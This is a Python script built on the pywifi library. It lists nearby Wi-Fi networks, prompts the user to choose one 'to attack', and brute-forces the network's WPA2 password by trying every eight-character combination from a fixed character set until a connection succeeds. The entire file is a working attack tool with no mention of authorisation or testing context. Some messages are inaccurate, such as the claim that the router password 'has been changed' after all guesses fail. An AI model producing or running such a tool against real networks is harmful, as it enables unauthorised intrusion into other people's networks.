import pywifi
import itertools
import time
from pywifi import const
#Password Naming Convention
charset = "01234567890aAbBcCdDeEfFgGhHiIjJkKlLmMnNoOpPqQrRsStTuUvVwWxXyYzZ"
#View Networks
def wifi_scan():
    wifi = pywifi.PyWiFi()
    interface = wifi.interfaces()[0]
    try:
        interface.scan()  
        time.sleep(2) 
        print("\nAvailable Wi-Fi Networks:")
        networks = interface.scan_results()
        if not networks:
            print("No Wi-Fi networks were found")
            return []
        # Show Networks and Signal
        for idx, network in enumerate(networks):
            print(f"{idx + 1}. SSID: {network.ssid}, Signal: {network.signal} dBm")
        return networks
    except Exception as e:
        print(f"Error scanning Wi-Fi networks: {e}")
        return []
#Password Cracking Function
def wifi_password_crack(wifi_name):
    wifi = pywifi.PyWiFi()
    interface = wifi.interfaces()[0]
    password_combinations = itertools.product(charset, repeat=8)
    # Función Probar Contraseña
    def try_password(password_tuple):
        password = ''.join(password_tuple)  
        profile = pywifi.Profile()
        profile.ssid = wifi_name
        profile.auth = const.AUTH_ALG_OPEN
        profile.akm.append(const.AKM_TYPE_WPA2PSK)
        profile.cipher = const.CIPHER_TYPE_CCMP
        profile.key = password
        interface.remove_all_network_profiles()  
        tmp_profile = interface.add_network_profile(profile)
        # Connector
        interface.connect(tmp_profile)
        start_time = time.time()
        # Verificator
        while time.time() - start_time < 5:
            if interface.status() == const.IFACE_CONNECTED:
                print(f"\nConnection successful! The password is: {password}")
                return True
            time.sleep(0.5)
        # Disconnect if it is not correct
        interface.disconnect()
        return False
    # Generator
    for password_tuple in password_combinations:
        password = ''.join(password_tuple)  
        print(f"testing: {password}")  
        if try_password(password_tuple):  
            break
    else:
        print("The router password has been changed.")
def main():
    networks = wifi_scan()
    if networks:
        try:
            choice = int(input("\nSelect the number of the Wi-Fi network you want to attack: "))
            if 1 <= choice <= len(networks):
                wifi_name = networks[choice - 1].ssid  
                print(f"\nu have selected the network: {wifi_name}")
                wifi_password_crack(wifi_name) 
            else:
                print("Invalid network number.")
        except ValueError:
            print("Please enter a valid number.")
    else:
        print("No available Wi-Fi networks were found.")
if __name__ == "__main__":
    main()